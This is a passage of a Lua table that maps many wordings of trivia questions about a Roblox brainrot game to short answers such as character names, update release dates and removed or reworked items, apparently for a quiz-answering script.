    ["1st machine release"] = "june2025",
    ["1st machine release date"] = "june2025",
    ["1st machine release day"] = "21",
    ["1st machine release month"] = "june",
    ["1st machine release year"] = "2025",
    ["1st machine sab"] = "rainbowmachine",
    ["1st machine year"] = "2025",
    ["1st og"] = "strawberryelephant",
    ["1st og brainrot"] = "strawberryelephant",
    ["1st og brainrot in game"] = "strawberryelephant",
    ["1st og brainrot in the game"] = "strawberryelephant",
    ["1st og in game"] = "strawberryelephant",
    ["1st og in the game"] = "strawberryelephant",
    ["1st removed brainrot"] = "tungtungtungsahur",
    ["1st reworked brainrot"] = "sammynispyderini",
    ["1st secret"] = "lavaccasaturnosaturnita",
    ["1st secret brainrot"] = "lavaccasaturnosaturnita",
    ["1st secret in sab"] = "lavaccasaturnosaturnita",
    ["1st secret in sub"] = "lavaccasaturnosaturnita",
    ["1st secret in the game"] = "lavaccasaturnosaturnita",
    ["1st snake"] = "hydraserpent",
    ["1st snake added"] = "hydraserpent",
    ["1st snake brainrot"] = "hydraserpent",
    ["1st snake brainrot added"] = "hydraserpent",
    ["1st snake brainrot ever added"] = "hydraserpent",
    ["1st snake brainrot in game"] = "hydraserpent",
    ["1st snake brainrot in sab"] = "hydraserpent",
    ["1st snake brainrot in the game"] = "hydraserpent",
    ["1st snake brainrot that was added"] = "hydraserpent",
    ["1st snake brainrot that was ever added"] = "hydraserpent",
    ["1st snake ever added"] = "hydraserpent",
    ["1st snake in game"] = "hydraserpent",
    ["1st snake in sab"] = "hydraserpent",
    ["1st snake in the game"] = "hydraserpent",
    ["1st snake that was added"] = "hydraserpent",
    ["1st snake that was ever added"] = "hydraserpent",
    ["1st taco"] = "tipitopitaco",
    ["1st taco brainrot"] = "tipitopitaco",
    ["1st taco in the game"] = "tipitopitaco",
    ["1st taco merchant"] = "sammynitruckini",
    ["1year"] = "1year",
    ["2 brainrots deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["2 brainrots remove"] = "tungtungtungsahurcrocidilopenisini",
    ["2 brainrots removed"] = "tungtungtungsahurcrocidilopenisini",
    ["2 brainrots that got remove"] = "tungtungtungsahurcrocidilopenisini",
    ["2 brainrots that got removed"] = "tungtungtungsahurcrocidilopenisini",
    ["2 brainrots that were deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["2 brainrots that were removed"] = "tungtungtungsahurcrocidilopenisini",
    ["2 deleted brainrots"] = "tungtungtungsahurcrocidilopenisini",
    ["2 removed brainrots"] = "tungtungtungsahurcrocidilopenisini",
    ["2013"] = "2013",
    ["2013 release year"] = "2013",
    ["2013 year"] = "2013",
    ["2026"] = "2026",
    ["2026 trait"] = "2026",
    ["2026 trait date"] = "december2025",
    ["2026 trait month"] = "december",
    ["2026 trait release"] = "december2025",
    ["2026 trait release date"] = "december2025",
    ["2026 trait release month"] = "december",
    ["2026 trait release year"] = "2025",
    ["2026 trait year"] = "2025",
    ["222"] = "222",
    ["26"] = "26",
    ["26 trait"] = "2026",
    ["26 trait date"] = "december2025",
    ["26 trait month"] = "december",
    ["26 trait release"] = "december2025",
    ["26 trait release date"] = "december2025",
    ["26 trait release month"] = "december",
    ["26 trait release year"] = "2025",
    ["26 trait year"] = "2025",
    ["2nd best"] = "strawberryelephant",
    ["2nd best brainrot"] = "strawberryelephant",
    ["2nd best brainrot in game"] = "strawberryelephant",
    ["2nd best brainrot in the game"] = "strawberryelephant",
    ["2nd best taco merchant"] = "nachorilla",
    ["2nd brainrot that got removed"] = "crocidilopenisini",
    ["2nd brainrot that was reworked"] = "unclitosamito",
    ["2nd fuse"] = "witchfuse",
    ["2nd fuse date"] = "october2025",
    ["2nd fuse day"] = "11",
    ["2nd fuse machine"] = "witchfuse",
    ["2nd fuse machine date"] = "october2025",
    ["2nd fuse machine day"] = "11",
    ["2nd fuse machine month"] = "october",
    ["2nd fuse machine release"] = "october2025",
    ["2nd fuse machine release date"] = "october2025",
    ["2nd fuse machine release day"] = "11",
    ["2nd fuse machine release month"] = "october",
    ["2nd fuse machine release year"] = "2025",
    ["2nd fuse machine year"] = "2025",
    ["2nd fuse month"] = "october",
    ["2nd fuse release"] = "october2025",
    ["2nd fuse release date"] = "october2025",
    ["2nd fuse release day"] = "11",
    ["2nd fuse release month"] = "october",
    ["2nd fuse release year"] = "2025",
    ["2nd fuse year"] = "2025",
    ["2nd name"] = "brakta",
    ["2nd name of sammy"] = "brakta",
    ["2nd name of sammys"] = "brakta",
    ["2nd og"] = "meowl",
    ["2nd og added"] = "meowl",
    ["2nd og added in sab"] = "meowl",
    ["2nd og added to sab"] = "meowl",
    ["2nd og brainrot"] = "meowl",
    ["2nd og in sab"] = "meowl",
    ["2nd og in the game"] = "meowl",
    ["2nd removed brainrot"] = "crocidilopenisini",
    ["2nd reworked brainrot"] = "unclitosamito",
    ["2nd taco merchant"] = "nachorilla",
    ["3 brainrots rework"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["3 brainrots reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["3 brainrots that got reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["3 brainrots that were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["3 headed"] = "hydraserpent",
    ["3 headed brainrot"] = "hydraserpent",
    ["3 headed brainrot added in todays update"] = "hydraserpent",
    ["3 headed brainrot added today"] = "hydraserpent",
    ["3 headed snake"] = "hydraserpent",
    ["3 headed snake brainrot"] = "hydraserpent",
    ["3 reworked brainrots"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["333"] = "333",
    ["3rd best taco merchant"] = "tacoturbotacorito",
    ["3rd brainrot that was reworked"] = "gattatinonyanino",
    ["3rd fuse"] = "santafuse",
    ["3rd fuse date"] = "december2025",
    ["3rd fuse day"] = "6",
    ["3rd fuse machine"] = "santafuse",
    ["3rd fuse machine date"] = "december2025",
    ["3rd fuse machine day"] = "6",
    ["3rd fuse machine month"] = "december",
    ["3rd fuse machine release"] = "december2025",
    ["3rd fuse machine release date"] = "december2025",
    ["3rd fuse machine release day"] = "6",
    ["3rd fuse machine release month"] = "december",
    ["3rd fuse machine release year"] = "2025",
    ["3rd fuse machine year"] = "2025",
    ["3rd fuse month"] = "december",
    ["3rd fuse release"] = "december2025",
    ["3rd fuse release date"] = "december2025",
    ["3rd fuse release day"] = "6",
    ["3rd fuse release month"] = "december",
    ["3rd fuse release year"] = "2025",
    ["3rd fuse year"] = "2025",
    ["3rd og"] = "skibiditoilet",
    ["3rd og brainrot"] = "skibiditoilet",
    ["3rd reworked brainrot"] = "gattatinonyanino",
    ["3rd taco merchant"] = "tacoturbotacorito",
    ["444"] = "444",
    ["4th 3 headed"] = "hydraserpent",
    ["4th 3 headed brainrot"] = "hydraserpent",
    ["4th 3 headed brainrot added"] = "hydraserpent",
    ["4th 3 headed brainrot in the game"] = "hydraserpent",
    ["4th best taco merchant"] = "burritobat",
    ["4th fuse"] = "divinefuse",
    ["4th fuse date"] = "march2026",
    ["4th fuse day"] = "7",
    ["4th fuse machine"] = "divinefuse",
    ["4th fuse machine date"] = "march2026",
    ["4th fuse machine day"] = "7",
    ["4th fuse machine month"] = "march",
    ["4th fuse machine release"] = "march2026",
    ["4th fuse machine release date"] = "march2026",
    ["4th fuse machine release day"] = "7",
    ["4th fuse machine release month"] = "march",
    ["4th fuse machine release year"] = "2026",
    ["4th fuse machine year"] = "2026",
    ["4th fuse month"] = "march",
    ["4th fuse release"] = "march2026",
    ["4th fuse release date"] = "march2026",
    ["4th fuse release day"] = "7",
    ["4th fuse release month"] = "march",
    ["4th fuse release year"] = "2026",
    ["4th fuse year"] = "2026",
    ["4th headed"] = "hydraserpent",
    ["4th of july trait"] = "firework",
    ["4th of july trait date"] = "july2025",
    ["4th of july trait day"] = "4",
    ["4th of july trait month"] = "july",
    ["4th of july trait release"] = "july2025",
    ["4th of july trait release date"] = "july2025",
    ["4th of july trait release day"] = "4",
    ["4th of july trait release month"] = "july",
    ["4th of july trait release year"] = "2025",
    ["4th of july trait year"] = "2025",
    ["4th og"] = "headlesshorseman",
    ["4th og brainrot"] = "headlesshorseman",
    ["4th taco merchant"] = "burritobat",
    ["4th three headed"] = "hydraserpent",
    ["4th three headed brainrot"] = "hydraserpent",
    ["4th three headed brainrot added"] = "hydraserpent",
    ["4th three headed brainrot in the game"] = "hydraserpent",
    ["555"] = "555",
    ["57 5"] = "candinifluffini",
    ["5th fuse"] = "summerfuse",
    ["5th fuse date"] = "may2026",
    ["5th fuse day"] = "23",
    ["5th fuse machine"] = "summerfuse",
    ["5th fuse machine date"] = "may2026",
    ["5th fuse machine day"] = "23",
    ["5th fuse machine month"] = "may",
    ["5th fuse machine release"] = "may2026",
    ["5th fuse machine release date"] = "may2026",
    ["5th fuse machine release day"] = "23",
    ["5th fuse machine release month"] = "may",
    ["5th fuse machine release year"] = "2026",
    ["5th fuse machine year"] = "2026",
    ["5th fuse month"] = "may",
    ["5th fuse release"] = "may2026",
    ["5th fuse release date"] = "may2026",
    ["5th fuse release day"] = "23",
    ["5th fuse release month"] = "may",
    ["5th fuse release year"] = "2026",
    ["5th fuse year"] = "2026",
    ["5th og"] = "johnpork",
    ["5th og brainrot"] = "johnpork",
    ["666"] = "666",
    ["67"] = "67",
    ["6th brainrot based off a mythical creature"] = "hydraserpent",
    ["6th brainrot based off mythical creature"] = "hydraserpent",
    ["6th brainrot based off of a mythical creature"] = "hydraserpent",
    ["6th brainrot based on a mythical creature"] = "hydraserpent",
    ["6th brainrot based on mythical creature"] = "hydraserpent",
    ["6th brainrot to be based off a mythical creature"] = "hydraserpent",
    ["6th brainrot to be based off of a mythical creature"] = "hydraserpent",
    ["6th brainrot to be based on a mythical creature"] = "hydraserpent",
    ["6th brainrot to be based on mythical creature"] = "hydraserpent",
    ["6th mythical"] = "hydraserpent",
    ["6th mythical brainrot"] = "hydraserpent",
    ["6th mythical creature"] = "hydraserpent",
    ["6th mythical creature brainrot"] = "hydraserpent",
    ["6th og"] = "spyderelephant",
    ["6th og brainrot"] = "spyderelephant",
    ["76"] = "76",
    ["777"] = "777",
    ["888"] = "888",
    ["95 income"] = "lafusemachine",
    ["95m"] = "lafusemachine",
    ["95m sec"] = "lafusemachine",
    ["999"] = "999",
    ["added in todays admin abuse"] = "lupaandlipa",
    ["added in todays update"] = "hydraserpent",
    ["added last saturday"] = "orchidox",
    ["added last week"] = "orchidox",
    ["added today"] = "hydraserpent",
    ["admin abuse"] = "jandel",
    ["admin abuse brainrot"] = "lupaandlipa",
    ["admin abuse trait"] = "sleepy",
    ["admin abuse war"] = "sleepy",
    ["admin abuse war trait"] = "sleepy",
    ["admin machine"] = "november2025",
    ["admin machine date"] = "november2025",
    ["admin machine day"] = "29",
    ["admin machine month"] = "november",
    ["admin machine release"] = "november2025",
    ["admin machine release date"] = "november2025",
    ["admin machine release day"] = "29",
    ["admin machine release month"] = "november",
    ["admin machine release year"] = "2025",
    ["admin machine year"] = "2025",
    ["age"] = "24",
    ["all brainrots that got removed"] = "tungtungtungsahurcrocidilopenisini",
    ["all brainrots that got reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["all brainrots that were removed"] = "tungtungtungsahurcrocidilopenisini",
    ["all brainrots that were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["all removed brainrots"] = "tungtungtungsahurcrocidilopenisini",
    ["all reworked brainrots"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["always put code"] = "67",
    ["always put codes"] = "67",
    ["am i competitive at"] = "valorant",
    ["america"] = "usa",
    ["anniversary"] = "anniversary",
    ["anniversary trait"] = "1year",
    ["anniversary trait date"] = "may2026",
    ["anniversary trait month"] = "may",
    ["anniversary trait release"] = "may2026",
    ["anniversary trait release date"] = "may2026",
    ["anniversary trait release month"] = "may",
    ["anniversary trait release year"] = "2026",
    ["anniversary trait year"] = "2026",
    ["antonio"] = "green",
    ["antonio color"] = "green",
    ["aquadragon"] = "dragonaquanini",
    ["aquanini"] = "DragonAquanini",
    ["arcadragon"] = "red",
    ["arcadragon color"] = "red",
    ["artist"] = "drake",
    ["asteroid trait"] = "cometstruck",
    ["asteroid trait date"] = "june2025",
    ["asteroid trait day"] = "28",
    ["asteroid trait month"] = "june",
    ["asteroid trait release"] = "june2025",
    ["asteroid trait release date"] = "june2025",
    ["asteroid trait release day"] = "28",
    ["asteroid trait release month"] = "june",
    ["asteroid trait release year"] = "2025",
    ["asteroid trait year"] = "2025",
    ["aura"] = "aura",
    ["avatar"] = "legoastronaut",
    ["backrooms"] = "backrooms",
    ["base in today update"] = "emperor",
    ["base in todays update"] = "emperor",
    ["base skin"] = "1of1",
    ["base skin admin"] = "1of1",
    ["base skin today"] = "1of1",
    ["baseball bat"] = "bat",
    ["baseballbat"] = "bat",
    ["bat"] = "bat",
    ["bee block"] = "august2026",
    ["bee block date"] = "august2026",
    ["bee block day"] = "22",
    ["bee block month"] = "august",
    ["bee block release"] = "august2026",
    ["bee block release date"] = "august2026",
    ["bee block release day"] = "22",
    ["bee block release month"] = "august",
    ["bee block release year"] = "2026",
    ["bee block year"] = "2026",
    ["bee gear"] = "flyingbee",
    ["bee loco"] = "beeloco",
    ["bee lucky"] = "august2026",
    ["bee lucky block"] = "august2026",
    ["bee lucky block best brainrot"] = "orchidox",
    ["bee lucky block brainrot"] = "orchidox",
    ["bee lucky block brainrot date"] = "august2026",
    ["bee lucky block brainrot day"] = "22",
    ["bee lucky block brainrot month"] = "august",
    ["bee lucky block brainrot release"] = "august2026",
    ["bee lucky block brainrot release date"] = "august2026",
    ["bee lucky block brainrot release day"] = "22",
    ["bee lucky block brainrot release month"] = "august",
    ["bee lucky block brainrot release year"] = "2026",
    ["bee lucky block brainrot year"] = "2026",
    ["bee lucky block date"] = "august2026",
    ["bee lucky block day"] = "22",
    ["bee lucky block in sab"] = "august2026",
    ["bee lucky block in sab date"] = "august2026",
    ["bee lucky block in sab day"] = "22",
    ["bee lucky block in sab month"] = "august",
    ["bee lucky block in sab release"] = "august2026",
    ["bee lucky block in sab release date"] = "august2026",
    ["bee lucky block in sab release day"] = "22",
    ["bee lucky block in sab release month"] = "august",
    ["bee lucky block in sab release year"] = "2026",
    ["bee lucky block in sab year"] = "2026",
    ["bee lucky block in the game"] = "august2026",
    ["bee lucky block in the game date"] = "august2026",
    ["bee lucky block in the game day"] = "22",
    ["bee lucky block in the game month"] = "august",
    ["bee lucky block in the game release"] = "august2026",
    ["bee lucky block in the game release date"] = "august2026",
    ["bee lucky block in the game release day"] = "22",
    ["bee lucky block in the game release month"] = "august",
    ["bee lucky block in the game release year"] = "2026",
    ["bee lucky block in the game year"] = "2026",
    ["bee lucky block month"] = "august",
    ["bee lucky block most op brainrot"] = "orchidox",
    ["bee lucky block op brainrot"] = "orchidox",
    ["bee lucky block release"] = "august2026",
    ["bee lucky block release date"] = "august2026",
    ["bee lucky block release day"] = "22",
    ["bee lucky block release month"] = "august",
    ["bee lucky block release year"] = "2026",
    ["bee lucky block year"] = "2026",
    ["bee lucky blocks"] = "august2026",
    ["bee lucky blocks date"] = "august2026",
    ["bee lucky blocks day"] = "22",
    ["bee lucky blocks month"] = "august",
    ["bee lucky blocks release"] = "august2026",
    ["bee lucky blocks release date"] = "august2026",
    ["bee lucky blocks release day"] = "22",
    ["bee lucky blocks release month"] = "august",
    ["bee lucky blocks release year"] = "2026",
    ["bee lucky blocks year"] = "2026",
    ["bee lucky date"] = "august2026",
    ["bee lucky day"] = "22",
    ["bee lucky month"] = "august",
    ["bee lucky release"] = "august2026",
    ["bee lucky release date"] = "august2026",
    ["bee lucky release day"] = "22",
    ["bee lucky release month"] = "august",
    ["bee lucky release year"] = "2026",
    ["bee lucky year"] = "2026",
    ["bee shop brainrot"] = "orchidox",
    ["bee shop brainrot date"] = "august2026",
    ["bee shop brainrot day"] = "22",
    ["bee shop brainrot month"] = "august",
    ["bee shop brainrot release"] = "august2026",
    ["bee shop brainrot release date"] = "august2026",
    ["bee shop brainrot release day"] = "22",
    ["bee shop brainrot release month"] = "august",
    ["bee shop brainrot release year"] = "2026",
    ["bee shop brainrot year"] = "2026",
    ["bee update brainrot"] = "orchidox",
    ["bee update brainrot date"] = "august2026",
    ["bee update brainrot day"] = "22",
    ["bee update brainrot month"] = "august",
    ["bee update brainrot release"] = "august2026",
    ["bee update brainrot release date"] = "august2026",
    ["bee update brainrot release day"] = "22",
    ["bee update brainrot release month"] = "august",
    ["bee update brainrot release year"] = "2026",
    ["bee update brainrot year"] = "2026",
    ["beeloco"] = "beeloco",
    ["began making games"] = "2013",
    ["began making games in roblox"] = "2013",
    ["began making games in roblox release year"] = "2013",
    ["began making games in roblox year"] = "2013",
    ["began making games on roblox"] = "2013",
    ["began making games on roblox in"] = "2013",
    ["began making games on roblox in 2013"] = "2013",
    ["began making games on roblox in 2013 release year"] = "2013",
    ["began making games on roblox in 2013 year"] = "2013",
    ["began making games on roblox in release year"] = "2013",
    ["began making games on roblox in year"] = "2013",
    ["began making games on roblox release year"] = "2013",
    ["began making games on roblox year"] = "2013",
    ["began making games release year"] = "2013",
    ["began making games year"] = "2013",
    ["best admin abuse brainrot"] = "lupaandlipa",
    ["best bee block"] = "orchidox",
    ["best bee brainrot"] = "orchidox",
    ["best bee brainrot date"] = "august2026",
    ["best bee brainrot day"] = "22",
    ["best bee brainrot month"] = "august",
    ["best bee brainrot release"] = "august2026",
    ["best bee brainrot release date"] = "august2026",
    ["best bee brainrot release day"] = "22",
    ["best bee brainrot release month"] = "august",
    ["best bee brainrot release year"] = "2026",
    ["best bee brainrot year"] = "2026",
    ["best bee lucky"] = "orchidox",
    ["best bee lucky block"] = "orchidox",
    ["best bee lucky block brainrot"] = "orchidox",
    ["best bee lucky block brainrot date"] = "august2026",
    ["best bee lucky block brainrot day"] = "22",
    ["best bee lucky block brainrot month"] = "august",
    ["best bee lucky block brainrot release"] = "august2026",
    ["best bee lucky block brainrot release date"] = "august2026",
    ["best bee lucky block brainrot release day"] = "22",
    ["best bee lucky block brainrot release month"] = "august",
    ["best bee lucky block brainrot release year"] = "2026",
    ["best bee lucky block brainrot year"] = "2026",
    ["best bee shop"] = "orchidox",
    ["best bee shop brainrot"] = "orchidox",
    ["best bee shop brainrot date"] = "august2026",
    ["best bee shop brainrot day"] = "22",
    ["best bee shop brainrot month"] = "august",
    ["best bee shop brainrot release"] = "august2026",
    ["best bee shop brainrot release date"] = "august2026",
    ["best bee shop brainrot release day"] = "22",
    ["best bee shop brainrot release month"] = "august",
    ["best bee shop brainrot release year"] = "2026",
    ["best bee shop brainrot year"] = "2026",
    ["best bee update"] = "orchidox",
    ["best brainrot"] = "lupaandlipa",
    ["best brainrot added"] = "hydraserpent",
    ["best brainrot added admin abuse"] = "hydraserpent",
    ["best brainrot added in today admin abuse"] = "lupaandlipa",
    ["best brainrot added in today update"] = "lupaandlipa",
    ["best brainrot added in todays admin abuse"] = "lupaandlipa",
    ["best brainrot added in todays update"] = "lupaandlipa",
    ["best brainrot added last saturday"] = "orchidox",
    ["best brainrot added last saturday date"] = "august2026",
    ["best brainrot added last saturday day"] = "22",
    ["best brainrot added last saturday month"] = "august",
    ["best brainrot added last saturday release"] = "august2026",
    ["best brainrot added last saturday release date"] = "august2026",
    ["best brainrot added last saturday release day"] = "22",
    ["best brainrot added last saturday release month"] = "august",
    ["best brainrot added last saturday release year"] = "2026",
    ["best brainrot added last saturday year"] = "2026",
    ["best brainrot added last week"] = "orchidox",
    ["best brainrot added last week date"] = "august2026",
    ["best brainrot added last week day"] = "22",
    ["best brainrot added last week month"] = "august",
    ["best brainrot added last week release"] = "august2026",
    ["best brainrot added last week release date"] = "august2026",
    ["best brainrot added last week release day"] = "22",
    ["best brainrot added last week release month"] = "august",
    ["best brainrot added last week release year"] = "2026",
    ["best brainrot added last week year"] = "2026",
    ["best brainrot added today"] = "lupaandlipa",
    ["best brainrot admin abuse"] = "hydraserpent",
    ["best brainrot except"] = "strawberryelephant",
    ["best brainrot except spyder"] = "strawberryelephant",
    ["best brainrot except spyder elephant"] = "strawberryelephant",
    ["best brainrot except spyderelephant"] = "strawberryelephant",
    ["best brainrot from bee lucky"] = "orchidox",
    ["best brainrot from bee lucky block"] = "orchidox",
    ["best brainrot from bee lucky block date"] = "august2026",
    ["best brainrot from bee lucky block day"] = "22",
    ["best brainrot from bee lucky block month"] = "august",
    ["best brainrot from bee lucky block release"] = "august2026",
    ["best brainrot from bee lucky block release date"] = "august2026",
    ["best brainrot from bee lucky block release day"] = "22",
    ["best brainrot from bee lucky block release month"] = "august",
    ["best brainrot from bee lucky block release year"] = "2026",
    ["best brainrot from bee lucky block year"] = "2026",
    ["best brainrot from previous gamemode"] = "hydrabunny",
    ["best brainrot from previous ltm"] = "hydrabunny",
    ["best brainrot from the bee lucky block"] = "orchidox",
    ["best brainrot in"] = "lupaandlipa",
    ["best brainrot in admin abuse"] = "lupaandlipa",
    ["best brainrot in bee lucky"] = "orchidox",
    ["best brainrot in bee lucky block"] = "orchidox",
    ["best brainrot in bee lucky block date"] = "august2026",
    ["best brainrot in bee lucky block day"] = "22",
    ["best brainrot in bee lucky block month"] = "august",
    ["best brainrot in bee lucky block release"] = "august2026",
    ["best brainrot in bee lucky block release date"] = "august2026",
    ["best brainrot in bee lucky block release day"] = "22",
    ["best brainrot in bee lucky block release month"] = "august",
    ["best brainrot in bee lucky block release year"] = "2026",
    ["best brainrot in bee lucky block year"] = "2026",
    ["best brainrot in game"] = "lupaandlipa",
    ["best brainrot in game except spyder elephant"] = "strawberryelephant",
    ["best brainrot in game except spyderelephant"] = "strawberryelephant",
    ["best brainrot in previous gamemode"] = "hydrabunny",
    ["best brainrot in previous limited time mode"] = "hydrabunny",
    ["best brainrot in previous ltm"] = "hydrabunny",
    ["best brainrot in the"] = "lupaandlipa",
    ["best brainrot in the bee lucky block"] = "orchidox",
    ["best brainrot in the game"] = "lupaandlipa",
    ["best brainrot in the game except spyder elephant"] = "strawberryelephant",
    ["best brainrot in the game except spyderelephant"] = "strawberryelephant",
    ["best brainrot in the previous gamemode"] = "hydrabunny",
    ["best brainrot in today update"] = "lupaandlipa",
    ["best brainrot in todays admin abuse"] = "lupaandlipa",
    ["best brainrot in todays update"] = "lupaandlipa",
    ["best brainrot last saturday"] = "orchidox",
    ["best brainrot last week"] = "orchidox",
    ["best brainrot released last saturday"] = "orchidox",
    ["best brainrot released last saturday date"] = "august2026",
    ["best brainrot released last saturday day"] = "22",
    ["best brainrot released last saturday month"] = "august",
    ["best brainrot released last saturday release"] = "august2026",
    ["best brainrot released last saturday release date"] = "august2026",
    ["best brainrot released last saturday release day"] = "22",
    ["best brainrot released last saturday release month"] = "august",
    ["best brainrot released last saturday release year"] = "2026",
    ["best brainrot released last saturday year"] = "2026",
    ["best brainrot released last week"] = "orchidox",
    ["best brainrot released last week date"] = "august2026",
    ["best brainrot released last week day"] = "22",
    ["best brainrot released last week month"] = "august",
    ["best brainrot released last week release"] = "august2026",
    ["best brainrot released last week release date"] = "august2026",
    ["best brainrot released last week release day"] = "22",
    ["best brainrot released last week release month"] = "august",
    ["best brainrot released last week release year"] = "2026",
    ["best brainrot released last week year"] = "2026",
    ["best brainrot reskin"] = "sammynitruckini",
    ["best brainrot reskin me"] = "sammynitruckini",
    ["best brainrot reskin of me"] = "sammynitruckini",
    ["best brainrot reskin of sammy"] = "sammynitruckini",
    ["best brainrot reskin sammy"] = "sammynitruckini",
    ["best brainrot that was added in today update"] = "lupaandlipa",
    ["best brainrot that was added in todays admin abuse"] = "lupaandlipa",
    ["best brainrot that was added in todays update"] = "lupaandlipa",
    ["best brainrot that was added last saturday"] = "orchidox",
    ["best brainrot that was added last saturday date"] = "august2026",
    ["best brainrot that was added last saturday day"] = "22",
    ["best brainrot that was added last saturday month"] = "august",
    ["best brainrot that was added last saturday release"] = "august2026",
    ["best brainrot that was added last saturday release date"] = "august2026",
    ["best brainrot that was added last saturday release day"] = "22",
    ["best brainrot that was added last saturday release month"] = "august",
    ["best brainrot that was added last saturday release year"] = "2026",
    ["best brainrot that was added last saturday year"] = "2026",
    ["best brainrot that was added last week"] = "orchidox",
    ["best brainrot that was added last week date"] = "august2026",
    ["best brainrot that was added last week day"] = "22",
    ["best brainrot that was added last week month"] = "august",
    ["best brainrot that was added last week release"] = "august2026",
    ["best brainrot that was added last week release date"] = "august2026",
    ["best brainrot that was added last week release day"] = "22",
    ["best brainrot that was added last week release month"] = "august",
    ["best brainrot that was added last week release year"] = "2026",
    ["best brainrot that was added last week year"] = "2026",
    ["best brainrot that was added today"] = "lupaandlipa",
    ["best brainrot that was released last saturday"] = "orchidox",
    ["best brainrot that was released last saturday date"] = "august2026",
    ["best brainrot that was released last saturday day"] = "22",
    ["best brainrot that was released last saturday month"] = "august",
    ["best brainrot that was released last saturday release"] = "august2026",
    ["best brainrot that was released last saturday release date"] = "august2026",
    ["best brainrot that was released last saturday release day"] = "22",
    ["best brainrot that was released last saturday release month"] = "august",
    ["best brainrot that was released last saturday release year"] = "2026",
    ["best brainrot that was released last saturday year"] = "2026",
    ["best brainrot that was released last week"] = "orchidox",
    ["best brainrot that was released last week date"] = "august2026",
    ["best brainrot that was released last week day"] = "22",
    ["best brainrot that was released last week month"] = "august",
    ["best brainrot that was released last week release"] = "august2026",
    ["best brainrot that was released last week release date"] = "august2026",
    ["best brainrot that was released last week release day"] = "22",
    ["best brainrot that was released last week release month"] = "august",
    ["best brainrot that was released last week release year"] = "2026",
    ["best brainrot that was released last week year"] = "2026",
    ["best brainrot that we added today"] = "draculino",
    ["best brainrot today"] = "lupaandlipa",
    ["best brainrot today update"] = "hydraserpent",
    ["best brainrot todays update"] = "hydraserpent",
    ["best brainrot we added today"] = "draculino",
    ["best brainrot without"] = "strawberryelephant",
    ["best brainrot without spyder"] = "strawberryelephant",
    ["best brainrot without spyder elephant"] = "strawberryelephant",
    ["best brainrot without spyderelephant"] = "strawberryelephant",
    ["best egg"] = "dragonegg",
    ["best egg from new ltm"] = "dragonegg",
    ["best egg from previous gamemode"] = "hydrabunnyegg",
    ["best egg from previous ltm"] = "hydrabunnyegg",
    ["best egg from the new ltm"] = "dragonegg",
    ["best egg from this ltm"] = "dragonegg",
    ["best egg in current ltm"] = "dragonegg",
    ["best egg in game"] = "dragonegg",
    ["best egg in limited time mode"] = "dragonegg",
    ["best egg in ltm"] = "dragonegg",
    ["best egg in new ltm"] = "dragonegg",
    ["best egg in previous gamemode"] = "hydrabunnyegg",
    ["best egg in previous ltm"] = "hydrabunnyegg",
    ["best egg in the current limited time mode"] = "dragonegg",
    ["best egg in the current ltm"] = "dragonegg",
    ["best egg in the game"] = "dragonegg",
    ["best egg in the ltm"] = "dragonegg",
    ["best egg in the new gamemode"] = "dragonegg",
    ["best egg in the new limited time mode"] = "dragonegg",
    ["best egg in the new ltm"] = "dragonegg",
    ["best egg in this gamemode"] = "dragonegg",
    ["best egg in this limited time mode"] = "dragonegg",
    ["best egg in this ltm"] = "dragonegg",
    ["best egg that you can get in ltm"] = "dragonegg",
    ["best egg that you can get in new ltm"] = "dragonegg",
    ["best egg that you can get in new ltm or ltm"] = "dragonegg",
    ["best egg that you can get in this ltm"] = "dragonegg",
    ["best egg that you can obtain in this ltm"] = "dragonegg",
    ["best egg that you could get in ltm"] = "dragonegg",
    ["best egg that you could get in new ltm"] = "dragonegg",
    ["best egg that you could get in new ltm or ltm"] = "dragonegg",
    ["best egg you can get in this ltm"] = "dragonegg",
    ["best egg you can obtain in this ltm"] = "dragonegg",
    ["best fuse brainrot"] = "griffin",
    ["best fuse machine brainrot"] = "griffin",
    ["best looking mutation for meowl"] = "cyber",
    ["best looking mutation for meowl date"] = "april2026",
    ["best looking mutation for meowl day"] = "18",
    ["best looking mutation for meowl month"] = "april",
    ["best looking mutation for meowl release"] = "april2026",
    ["best looking mutation for meowl release date"] = "april2026",
    ["best looking mutation for meowl release day"] = "18",
    ["best looking mutation for meowl release month"] = "april",
    ["best looking mutation for meowl release year"] = "2026",
    ["best looking mutation for meowl year"] = "2026",
    ["best looking mutation on meowl"] = "cyber",
    ["best looking mutation on meowl date"] = "april2026",
    ["best looking mutation on meowl day"] = "18",
    ["best looking mutation on meowl month"] = "april",
    ["best looking mutation on meowl release"] = "april2026",
    ["best looking mutation on meowl release date"] = "april2026",
    ["best looking mutation on meowl release day"] = "18",
    ["best looking mutation on meowl release month"] = "april",
    ["best looking mutation on meowl release year"] = "2026",
    ["best looking mutation on meowl year"] = "2026",
    ["best merchant taco"] = "sammynitruckini",
    ["best mutation"] = "crystal",
    ["best mutation currently"] = "crystal",
    ["best mutation for meowl visually"] = "cyber",
    ["best mutation for meowl visually date"] = "april2026",
    ["best mutation for meowl visually day"] = "18",
    ["best mutation for meowl visually month"] = "april",
    ["best mutation for meowl visually release"] = "april2026",
    ["best mutation for meowl visually release date"] = "april2026",
    ["best mutation for meowl visually release day"] = "18",
    ["best mutation for meowl visually release month"] = "april",
    ["best mutation for meowl visually release year"] = "2026",
    ["best mutation for meowl visually year"] = "2026",
    ["best mutation for my favorite brainrot visually"] = "cyber",
    ["best mutation right now"] = "crystal",
    ["best mutation rn"] = "crystal",
    ["best new brainrot"] = "draculino",
    ["best new brainrot in ltm"] = "draculino",
    ["best new brainrot in the ltm"] = "draculino",
    ["best reskin"] = "sammynitruckini",
    ["best reskin me"] = "sammynitruckini",
    ["best reskin of me"] = "sammynitruckini",
    ["best reskin of sammy"] = "sammynitruckini",
    ["best reskin sammy"] = "sammynitruckini",
    ["best taco"] = "latacocombinasion",
    ["best taco brainrot"] = "latacocombinasion",
    ["best taco merchant"] = "sammynitruckini",
    ["best visual mutation for favorite brainrot"] = "cyber",
    ["best visual mutation for favorite brainrot date"] = "april2026",
